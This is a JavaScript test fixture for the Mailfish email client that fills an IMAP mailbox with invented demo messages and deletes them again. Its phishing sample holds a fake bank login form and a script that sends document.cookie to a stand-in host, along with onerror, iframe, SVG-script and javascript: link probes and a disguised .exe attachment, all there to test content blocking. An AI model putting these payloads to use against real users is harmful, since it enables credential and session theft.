// Mailfish – demo messages for the screenshots and the end-to-end tests.
//
// Fills a test mailbox with a small, invented world (RFC 2606 names only): a newsletter with remote
// pictures and a tracking pixel, a phishing attempt with a script, a form and a link that lies,
// attachments, a conversation, a mailing list … and removes all of it again.
//
// Everything this file puts on the server carries the header "X-Mailfish-Demo: 1" and lives in the
// inbox, in Sent, in Drafts or in the folders named in DEMO_FOLDERS – cleanup() deletes exactly that.
//
// Copyright (C) 2026 Jan-Maurice Dahlmanns (Bugfish) – GPL-3.0-only.
import { createRequire } from 'node:module';
import zlib from 'node:zlib';

const require = createRequire(import.meta.url);
const { ImapFlow } = require('imapflow');
const MailComposer = require('nodemailer/lib/mail-composer');

export const ME = { name: 'Anna Lindqvist', address: 'anna@example.org' };
export const DEMO_FOLDERS = ['Projects', 'Projects/Website relaunch', 'Receipts', 'Travel'];
const MARK = 'X-Mailfish-Demo';

/* ------------------------------------------------------------------ */
/* A tiny PNG encoder, so the demo pictures need no files               */
/* ------------------------------------------------------------------ */

const CRC = (() => {
  const table = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    table[n] = c >>> 0;
  }
  return (buffer) => {
    let c = 0xffffffff;
    for (const byte of buffer) c = table[(c ^ byte) & 0xff] ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
})();

function chunk(type, data) {
  const head = Buffer.alloc(8);
  head.writeUInt32BE(data.length, 0);
  head.write(type, 4, 'latin1');
  const crc = Buffer.alloc(4);
  crc.writeUInt32BE(CRC(Buffer.concat([head.subarray(4), data])), 0);
  return Buffer.concat([head, data, crc]);
}

/** A picture drawn by a function (x, y) → [r, g, b], both between 0 and 1. */
export function png(width, height, paint) {
  const raw = Buffer.alloc((width * 3 + 1) * height);
  for (let y = 0; y < height; y++) {
    const row = y * (width * 3 + 1);
    for (let x = 0; x < width; x++) {
      const [r, g, b] = paint(x / (width - 1), y / (height - 1));
      raw[row + 1 + x * 3] = Math.max(0, Math.min(255, Math.round(r)));
      raw[row + 2 + x * 3] = Math.max(0, Math.min(255, Math.round(g)));
      raw[row + 3 + x * 3] = Math.max(0, Math.min(255, Math.round(b)));
    }
  }
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 8;
  header[9] = 2;
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', header), chunk('IDAT', zlib.deflateSync(raw, { level: 9 })), chunk('IEND', Buffer.alloc(0))]);
}

/** A mountain lake at dusk – the "photo" of the demo. */
export function landscape(width = 640, height = 360, hue = 0) {
  return png(width, height, (x, y) => {
    const ridge = 0.52 + 0.13 * Math.sin(x * 5.1 + hue) + 0.07 * Math.sin(x * 13.7 + 1.3 + hue) + 0.03 * Math.sin(x * 31 + hue);
    const far = 0.44 + 0.09 * Math.sin(x * 3.3 + 2 + hue) + 0.05 * Math.sin(x * 9.1 + hue);
    const sun = Math.exp(-((x - 0.7) ** 2 + (y - 0.3) ** 2) * 40);
    if (y > 0.78) {
      const ripple = 0.5 + 0.5 * Math.sin(y * 260 + Math.sin(x * 30) * 2);
      return [28 + 60 * sun + ripple * 10, 78 + 40 * sun + ripple * 14, 104 + ripple * 18];
    }
    if (y > ridge) return [22, 48 + (y - ridge) * 60, 58 + (y - ridge) * 40];
    if (y > far) return [58, 92, 112];
    return [250 * sun + 36 + y * 190, 200 * sun + 70 + y * 120, 130 + y * 60 - 60 * sun];
  });
}

const flat = (r, g, b) => png(8, 8, () => [r, g, b]);

/* ------------------------------------------------------------------ */
/* The messages                                                         */
/* ------------------------------------------------------------------ */

const person = (name, address) => ({ name, address });
const JONAS = person('Jonas Weber', 'jonas.weber@example.com');
const MIRA = person('Mira Okafor', 'mira@okafor-design.example');
const LEA = person('Lea Brandt', 'lea.brandt@example.net');
const TOMAS = person('Tomás Herrera', 'tomas@herrera-consulting.example');

const AUTH_PASS = (domain) => `mx.example.org; spf=pass smtp.mailfrom=${domain}; dkim=pass header.d=${domain}; dmarc=pass header.from=${domain}`;

const page = (inner) => `<!DOCTYPE html><html><head><meta charset="utf-8"></head><body style="margin:0;font-family:Segoe UI,Arial,sans-serif;font-size:15px;line-height:1.55;color:#1f2933">${inner}</body></html>`;

function newsletter(trackerBase) {
  const base = trackerBase ?? 'https://cdn.northwind-outdoors.example';
  return page(`
<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#eef2f1"><tr><td align="center" style="padding:24px 12px">
<table role="presentation" width="600" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:12px;overflow:hidden">
<tr><td style="background:#0f5c4d;padding:22px 28px;color:#ffffff;font-size:22px;font-weight:700;letter-spacing:.02em">Northwind Outdoors</td></tr>
<tr><td><img src="${base}/hero-autumn.jpg" width="600" height="260" alt="Autumn collection" style="display:block;width:100%;height:auto;background:#cfe3dc"></td></tr>
<tr><td style="padding:26px 28px">
<h1 style="margin:0 0 10px;font-size:24px;color:#0f5c4d">The autumn trails are calling</h1>
<p style="margin:0 0 16px">Hi Anna, the first frost is two weeks away. Our new merino layers and the lighter <b>Fjell 38</b> pack have just arrived – members get 15 % off until Sunday.</p>
<p style="margin:0 0 22px"><a href="https://shop.northwind-outdoors.example/autumn?utm_source=newsletter&amp;utm_medium=email&amp;utm_campaign=autumn26&amp;mc_eid=8f3a91c2" style="display:inline-block;background:#0f5c4d;color:#ffffff;text-decoration:none;padding:11px 22px;border-radius:8px;font-weight:600">See the collection</a></p>
<table role="presentation" width="100%" cellpadding="0" cellspacing="0"><tr>
<td width="50%" style="padding-right:8px"><img src="${base}/pack-fjell38.jpg" width="264" height="180" alt="Fjell 38 backpack" style="display:block;width:100%;background:#dfe9e6;border-radius:8px"><p style="margin:8px 0 0;font-weight:600">Fjell 38 backpack</p><p style="margin:0;color:#52606d">1.1 kg · 189 €</p></td>
<td width="50%" style="padding-left:8px"><img src="${base}/merino-crew.jpg" width="264" height="180" alt="Merino crew" style="display:block;width:100%;background:#dfe9e6;border-radius:8px"><p style="margin:8px 0 0;font-weight:600">Merino crew 200</p><p style="margin:0;color:#52606d">four colours · 79 €</p></td>
</tr></table>
</td></tr>
<tr><td style="padding:18px 28px;background:#f5f7f6;color:#7b8794;font-size:12px">You receive this because you joined the Northwind club. <a href="https://news.northwind-outdoors.example/unsubscribe?u=8f3a91c2" style="color:#7b8794">Unsubscribe</a> · Northwind Outdoors, Fjordgata 12, Bergen</td></tr>
</table></td></tr></table>
<img src="${base}/open.gif?u=8f3a91c2&amp;c=autumn26" width="1" height="1" alt="" style="display:none">
<img src="https://track.mailmetrics.example/o/8f3a91c2/pixel.png" width="1" height="1" alt="">`);
}

function phishing(probeBase) {
  const probe = probeBase ?? 'http://203.0.113.7';
  return page(`
<div style="max-width:560px;margin:0 auto;padding:24px">
<h2 style="color:#b42318">Your online banking access will be suspended</h2>
<p>Dear customer,</p>
<p>we noticed an unusual sign-in to your account. To keep your access, confirm your details within <b>24 hours</b>.</p>
<p><a href="${probe}/login.php?session=7f2c&amp;next=verify">https://www.hansabank.example/secure/login</a></p>
<form action="${probe}/collect" method="post"><input name="iban" placeholder="IBAN"><input name="pin" type="password" placeholder="PIN"><button>Confirm</button></form>
<script>document.title = 'pwned'; new Image().src = '${probe}/script-ran?c=' + encodeURIComponent(document.cookie); top.location = '${probe}/redirect';</script>
<img src="x" onerror="fetch('${probe}/onerror')">
<iframe src="${probe}/frame" width="1" height="1"></iframe>
<object data="${probe}/object"></object>
<link rel="stylesheet" href="${probe}/style.css">
<style>@import url('${probe}/import.css'); body { background: url('${probe}/background.png'); }</style>
<meta http-equiv="refresh" content="0;url=${probe}/refresh">
<svg width="1" height="1"><script>fetch('${probe}/svg-script')</script><image href="${probe}/svg-image.png" /></svg>
<a href="javascript:fetch('${probe}/js-link')">Open the secure form</a>
<p style="color:#7b8794;font-size:12px">Hansabank AG · This message was generated automatically.</p>
</div>`);
}

/**
 * The demo messages, newest first. `now` anchors the dates; `probeBase` replaces the addresses of
 * the hostile content (the tests point it at a listener of their own to prove nothing is contacted).
 */
export function demoMessages(now = Date.now(), options = {}) {
  const ago = (hours) => new Date(now - hours * 3600e3);
  const photo = landscape(640, 360, 0);
  const photo2 = landscape(640, 360, 2.2);
  const thread = '<lunch-1@example.com>';
  const list = [
    {
      folder: 'INBOX',
      from: JONAS,
      to: [ME],
      cc: [MIRA],
      subject: 'Re: Lunch on Friday?',
      date: ago(0.6),
      messageId: '<lunch-3@example.com>',
      inReplyTo: '<lunch-2@okafor-design.example>',
      references: [thread, '<lunch-2@okafor-design.example>'],
      text: 'Perfect, 12:30 at Café Linden it is. I will book a table for three.\n\nJonas\n\n> Friday works for me. Linden at 12:30?\n> Mira',
      auth: AUTH_PASS('example.com'),
    },
    {
      folder: 'INBOX',
      from: person('Northwind Outdoors', 'news@northwind-outdoors.example'),
      to: [ME],
      subject: 'The autumn trails are calling – 15 % for members',
      date: ago(2.2),
      html: newsletter(options.trackerBase),
      text: 'The autumn trails are calling. See the collection: https://shop.northwind-outdoors.example/autumn',
      // The way the message took, for the analysis of the developer tools (addresses from the documentation ranges).
      received: [
        ['mx1.example.org', 'out-17.mailer.northwind-outdoors.example', '198.51.100.17', 'ESMTPS', 3],
        ['out-17.mailer.northwind-outdoors.example', 'queue.mailer.northwind-outdoors.example', '10.20.4.11', 'ESMTP', 2],
        ['queue.mailer.northwind-outdoors.example', 'campaigns.northwind-outdoors.example', '10.20.1.5', 'HTTP', 0],
      ],
      headers: { 'List-Unsubscribe': '<https://news.northwind-outdoors.example/unsubscribe?u=8f3a91c2>, <mailto:unsubscribe@northwind-outdoors.example?subject=unsubscribe>', 'List-Unsubscribe-Post': 'List-Unsubscribe=One-Click', 'List-Id': 'Northwind club <club.northwind-outdoors.example>', Precedence: 'bulk' },
      auth: AUTH_PASS('northwind-outdoors.example'),
    },
    {
      folder: 'INBOX',
      from: MIRA,
      to: [ME],
      subject: 'Website relaunch – final designs and timeline',
      date: ago(4.5),
      flags: ['\\Flagged'],
      keywords: ['$label2'],
      html: page(`<p>Hi Anna,</p><p>the final designs are attached, together with the timeline we agreed on in the workshop. Three things I would like your opinion on:</p><ol><li>the darker header on the start page,</li><li>the shorter contact form,</li><li>whether the launch can move to <b>14 November</b>.</li></ol><p>The preview of the start page:</p><p><img src="cid:preview@demo" alt="Start page" width="520" style="max-width:100%;border-radius:8px"></p><p>Best,<br>Mira</p><p style="color:#7b8794">Mira Okafor · Okafor Design · +49 30 555 01 42</p>`),
      attachments: [
        { filename: 'start-page.png', content: photo, contentType: 'image/png', cid: 'preview@demo', contentDisposition: 'inline' },
        { filename: 'Relaunch-designs-v4.pdf', content: Buffer.from('%PDF-1.4\n% demo file\n' + 'x'.repeat(184000)), contentType: 'application/pdf' },
        { filename: 'moodboard.png', content: photo2, contentType: 'image/png' },
        { filename: 'Timeline.xlsx', content: Buffer.from('PK demo ' + 'y'.repeat(23000)), contentType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet' },
        { filename: 'notes.txt', content: Buffer.from('Workshop notes\n==============\n\n- header: darker variant preferred\n- form: three fields are enough\n- launch: 14 November if the texts arrive by the 3rd\n'), contentType: 'text/plain' },
      ],
      auth: AUTH_PASS('okafor-design.example'),
    },
    {
      folder: 'INBOX',
      from: person('security@hansabank.example', 'alerts@hb-secure-login.example'),
      to: [ME],
      subject: 'Action required: your access will be suspended',
      date: ago(7),
      html: phishing(options.probeBase),
      attachments: [{ filename: 'Account-statement.pdf.exe', content: Buffer.from('MZ demo – not a program'), contentType: 'application/octet-stream' }],
      headers: { 'X-Priority': '1' },
      auth: 'mx.example.org; spf=fail smtp.mailfrom=hb-secure-login.example; dkim=none; dmarc=fail header.from=hb-secure-login.example',
    },
    {
      folder: 'INBOX',
      from: MIRA,
      to: [ME, JONAS],
      subject: 'Re: Lunch on Friday?',
      date: ago(20),
      seen: true,
      messageId: '<lunch-2@okafor-design.example>',
      inReplyTo: thread,
      references: [thread],
      text: 'Friday works for me. Linden at 12:30?\nMira\n\n> Shall we have lunch on Friday? I would like to hear how the relaunch is going.\n> Jonas',
      auth: AUTH_PASS('okafor-design.example'),
    },
    {
      folder: 'INBOX',
      from: JONAS,
      to: [ME, MIRA],
      subject: 'Lunch on Friday?',
      date: ago(26),
      seen: true,
      messageId: thread,
      text: 'Shall we have lunch on Friday? I would like to hear how the relaunch is going.\nJonas',
      auth: AUTH_PASS('example.com'),
    },
    {
      folder: 'INBOX',
      from: TOMAS,
      to: [ME],
      subject: 'Contract draft for the maintenance agreement',
      date: ago(29),
      seen: true,
      answered: true,
      html: page(`<p>Dear Ms Lindqvist,</p><p>please find the draft of the maintenance agreement attached. The changes from our call are marked in section 4 (response times) and section 7 (termination).</p><p>I would be grateful for your comments by the end of next week.</p><p>Kind regards<br>Tomás Herrera</p>`),
      attachments: [{ filename: 'Maintenance-agreement-draft.docx', content: Buffer.from('PK demo ' + 'z'.repeat(61000)), contentType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document' }],
      headers: { 'Disposition-Notification-To': `${TOMAS.name} <${TOMAS.address}>` },
      auth: AUTH_PASS('herrera-consulting.example'),
    },
    {
      folder: 'INBOX',
      from: person('Lea Brandt', LEA.address),
      to: [ME],
      subject: 'Photos from the hike 🏔️',
      date: ago(50),
      seen: true,
      keywords: ['$label3'],
      html: page(`<p>Hej Anna!</p><p>What a weekend. Here are my two favourites – the lake just before sunset and the ridge on Sunday morning.</p><p><img src="cid:lake@demo" width="520" alt="The lake" style="max-width:100%;border-radius:8px"></p><p><img src="cid:ridge@demo" width="520" alt="The ridge" style="max-width:100%;border-radius:8px"></p><p>Next time we take the northern route. 🥾</p><p>Lea</p>`),
      attachments: [
        { filename: 'lake.png', content: photo, contentType: 'image/png', cid: 'lake@demo', contentDisposition: 'inline' },
        { filename: 'ridge.png', content: photo2, contentType: 'image/png', cid: 'ridge@demo', contentDisposition: 'inline' },
      ],
      auth: AUTH_PASS('example.net'),
    },
    {
      folder: 'INBOX',
      from: person('Kestrel Hosting', 'status@kestrel-hosting.example'),
      to: [ME],
      subject: 'Scheduled maintenance tonight, 23:00–01:00 CET',
      date: ago(54),
      seen: true,
      flags: ['\\Flagged'],
      keywords: ['$label1'],
      text: 'Hello,\n\nwe will update the storage cluster of your web server tonight between 23:00 and 01:00 CET. Your site stays online; file uploads may fail for a few minutes.\n\nNo action is needed.\n\nKestrel Hosting – status.kestrel-hosting.example',
      headers: { 'X-Priority': '1', Importance: 'high' },
      auth: AUTH_PASS('kestrel-hosting.example'),
    },
    {
      folder: 'INBOX',
      from: person('Dev list', 'dev@lists.openatlas.example'),
      to: [person('dev', 'dev@lists.openatlas.example')],
      subject: '[dev] Release 2.4 is out',
      date: ago(74),
      seen: true,
      text: 'Hi all,\n\nOpenAtlas 2.4 has been tagged. Highlights:\n\n  * vector tiles are rendered three times faster\n  * the importer understands GeoPackage\n  * 41 bugs fixed\n\nThanks to everyone who tested the release candidates.\n\n-- \nYou receive this message because you are subscribed to dev@lists.openatlas.example.',
      headers: { 'List-Id': 'OpenAtlas developers <dev.lists.openatlas.example>', 'List-Unsubscribe': '<mailto:dev-leave@lists.openatlas.example>', Precedence: 'list' },
      auth: AUTH_PASS('lists.openatlas.example'),
    },
    {
      folder: 'INBOX',
      from: person('Stadtbibliothek', 'service@stadtbibliothek.example'),
      to: [ME],
      subject: 'Your loans are due on Thursday',
      date: ago(98),
      seen: true,
      text: 'Dear reader,\n\ntwo of your loans are due on Thursday:\n\n  - The Overstory\n  - Wanderlust: A History of Walking\n\nYou can renew them once in your account.\n\nYour library',
      auth: AUTH_PASS('stadtbibliothek.example'),
    },
    {
      folder: 'INBOX',
      from: person('Fjordline Ferries', 'booking@fjordline-ferries.example'),
      to: [ME],
      subject: 'Booking confirmation FL-48213: Hirtshals – Bergen',
      date: ago(170),
      seen: true,
      keywords: ['$label3'],
      html: page(`<p>Dear Anna Lindqvist,</p><p>thank you for your booking. Your tickets are attached.</p><table cellpadding="6" style="border-collapse:collapse"><tr><td style="color:#7b8794">Booking</td><td><b>FL-48213</b></td></tr><tr><td style="color:#7b8794">Route</td><td>Hirtshals → Bergen</td></tr><tr><td style="color:#7b8794">Departure</td><td>Sat, 20:00</td></tr><tr><td style="color:#7b8794">Cabin</td><td>2-berth, sea view</td></tr></table><p>Check-in closes 60 minutes before departure.</p>`),
      attachments: [{ filename: 'Tickets-FL-48213.pdf', content: Buffer.from('%PDF-1.4\n% demo\n' + 't'.repeat(96000)), contentType: 'application/pdf' }],
      auth: AUTH_PASS('fjordline-ferries.example'),
    },
    {
      folder: 'INBOX',
      from: person('Papeterie Blau', 'orders@papeterie-blau.example'),
      to: [ME],
      subject: 'Invoice 2026-1183',
      date: ago(220),
      seen: true,
      text: 'Thank you for your order. The invoice is attached.\n\nPapeterie Blau',
      attachments: [{ filename: 'Invoice-2026-1183.pdf', content: Buffer.from('%PDF-1.4\n% demo\n' + 'i'.repeat(48000)), contentType: 'application/pdf' }],
      auth: AUTH_PASS('papeterie-blau.example'),
    },
    {
      folder: 'Sent',
      from: ME,
      to: [TOMAS],
      subject: 'Re: Contract draft for the maintenance agreement',
      date: ago(27),
      seen: true,
      text: 'Dear Mr Herrera,\n\nthank you. Section 4 is fine; in section 7 I would prefer three months instead of six. I will send the marked-up file tomorrow.\n\nKind regards\nAnna Lindqvist',
    },
    {
      folder: 'Sent',
      from: ME,
      to: [LEA],
      subject: 'Northern route in October?',
      date: ago(60),
      seen: true,
      text: 'Hej Lea,\n\nI checked the huts: two of them are open until mid-October. Shall we plan the northern route for the second weekend?\n\nAnna',
    },
    {
      folder: 'Drafts',
      from: ME,
      to: [MIRA],
      subject: 'Re: Website relaunch – final designs and timeline',
      date: ago(3),
      seen: true,
      draft: true,
      text: 'Hi Mira,\n\nthe darker header looks great. About the launch date',
    },
    {
      folder: 'Projects/Website relaunch',
      from: MIRA,
      to: [ME],
      subject: 'Workshop summary',
      date: ago(300),
      seen: true,
      text: 'Hi Anna,\n\nthe summary of the workshop, as promised: goals, audiences and the page tree. See you on Tuesday.\n\nMira',
    },
    {
      folder: 'Receipts',
      from: person('Kestrel Hosting', 'billing@kestrel-hosting.example'),
      to: [ME],
      subject: 'Receipt for October',
      date: ago(400),
      seen: true,
      text: 'Your payment of 14.90 € has been received. Thank you.',
    },
    {
      folder: 'Travel',
      from: person('Fjordline Ferries', 'booking@fjordline-ferries.example'),
      to: [ME],
      subject: 'Your cabin upgrade',
      date: ago(190),
      seen: true,
      text: 'Good news: your cabin has been upgraded to a sea view cabin at no extra cost.',
    },
  ];
  return list;
}

/** Builds the RFC 5322 text of one demo message. */
export async function buildRaw(message) {
  const address = (p) => ({ name: p.name, address: p.address });
  const composer = new MailComposer({
    from: address(message.from),
    to: (message.to ?? []).map(address),
    cc: (message.cc ?? []).map(address),
    subject: message.subject,
    date: message.date,
    messageId: message.messageId,
    inReplyTo: message.inReplyTo,
    references: message.references,
    text: message.text,
    html: message.html,
    attachments: message.attachments,
    headers: {
      [MARK]: '1',
      ...(message.auth ? { 'Authentication-Results': message.auth } : {}),
      ...(message.received
        ? { Received: message.received.map(([by, from, ip, via, seconds]) => `from ${from} (${from} [${ip}]) by ${by} with ${via} id ${Math.abs(ip.split('.').reduce((n, part) => n * 31 + Number(part), 7)).toString(36).toUpperCase()}; ${new Date(new Date(message.date).getTime() + seconds * 1000).toUTCString().replace('GMT', '+0000')}`) }
        : {}),
      ...(message.headers ?? {}),
    },
  });
  return await composer.compile().build();
}

export function connect(account) {
  return new ImapFlow({ host: account.host, port: account.port ?? 993, secure: true, auth: { user: account.user, pass: account.password }, logger: false, tls: { servername: account.host } });
}

async function folderMap(client) {
  const folders = await client.list();
  const byRole = { INBOX: 'INBOX' };
  for (const folder of folders) {
    if (folder.specialUse === '\\Sent') byRole.Sent = folder.path;
    if (folder.specialUse === '\\Drafts') byRole.Drafts = folder.path;
    if (folder.specialUse === '\\Junk') byRole.Junk = folder.path;
    if (folder.specialUse === '\\Trash') byRole.Trash = folder.path;
  }
  for (const name of ['Sent', 'Drafts', 'Junk', 'Trash']) byRole[name] ??= folders.find((f) => f.path.toLowerCase() === name.toLowerCase())?.path;
  byRole.Junk ??= folders.find((f) => /^(spam|junk)$/i.test(f.path))?.path;
  const delimiter = folders.find((f) => f.delimiter)?.delimiter ?? '/';
  return { folders, byRole, delimiter };
}

/**
 * Puts the demo messages into the mailbox. `account` is { host, port?, user, password }.
 * Returns how many messages were stored.
 */
export async function seed(account, options = {}) {
  const client = connect(account);
  await client.connect();
  let count = 0;
  try {
    const { folders, byRole, delimiter } = await folderMap(client);
    const have = new Set(folders.map((f) => f.path));
    const real = (name) => byRole[name] ?? name.split('/').join(delimiter);
    if (options.folders !== false) {
      for (const name of DEMO_FOLDERS) {
        const path = name.split('/').join(delimiter);
        if (!have.has(path)) {
          await client.mailboxCreate(path);
          await client.mailboxSubscribe(path).catch(() => undefined);
          have.add(path);
        }
      }
    }
    const messages = (options.messages ?? demoMessages(options.now, options)).filter((m) => options.folders !== false || !DEMO_FOLDERS.includes(m.folder));
    // Oldest first, so the newest message gets the highest UID.
    for (const message of [...messages].sort((a, b) => a.date - b.date)) {
      const path = real(message.folder);
      if (!have.has(path)) continue;
      const flags = [...(message.flags ?? []), ...(message.keywords ?? [])];
      if (message.seen) flags.push('\\Seen');
      if (message.answered) flags.push('\\Answered');
      if (message.draft) flags.push('\\Draft');
      await client.append(path, await buildRaw(message), flags, message.date);
      count++;
    }
  } finally {
    await client.logout().catch(() => undefined);
  }
  return count;
}

/** Removes every demo message and the demo folders. Returns how many messages were deleted. */
export async function cleanup(account, options = {}) {
  const client = connect(account);
  await client.connect();
  let removed = 0;
  try {
    const { folders, delimiter } = await folderMap(client);
    const demoPaths = new Set(DEMO_FOLDERS.map((name) => name.split('/').join(delimiter)));
    for (const folder of folders) {
      if (folder.flags?.has('\\Noselect')) continue;
      const lock = await client.getMailboxLock(folder.path);
      try {
        const found = options.everything ? await client.search({ all: true }, { uid: true }) : await client.search({ header: { [MARK]: '1' } }, { uid: true });
        if (found && found.length) {
          await client.messageDelete(found, { uid: true });
          removed += found.length;
        }
      } finally {
        lock.release();
      }
    }
    for (const path of [...demoPaths].sort((a, b) => b.length - a.length)) {
      if (folders.some((f) => f.path === path)) await client.mailboxDelete(path).catch(() => undefined);
    }
  } finally {
    await client.logout().catch(() => undefined);
  }
  return removed;
}

// Run directly: node test/demo-mail.mjs seed|clean  (uses the first account of test/.accounts.json)
if (process.argv[1] && import.meta.url.endsWith(process.argv[1].replace(/\\/g, '/').split('/').pop() ?? '\u0000') && ['seed', 'clean'].includes(process.argv[2] ?? '')) {
  const fs = await import('node:fs');
  const file = new URL('./.accounts.json', import.meta.url);
  if (!fs.existsSync(file)) {
    console.error('test/.accounts.json is missing – copy accounts.example.json and fill it in.');
    process.exit(1);
  }
  const config = JSON.parse(fs.readFileSync(file, 'utf8'));
  const first = config.accounts[0];
  const account = { host: config.host, port: config.imapPort, user: first.username ?? first.email, password: first.password };
  if (process.argv[2] === 'seed') console.log(`stored ${await seed(account)} demo messages`);
  else console.log(`removed ${await cleanup(account)} demo messages`);
}
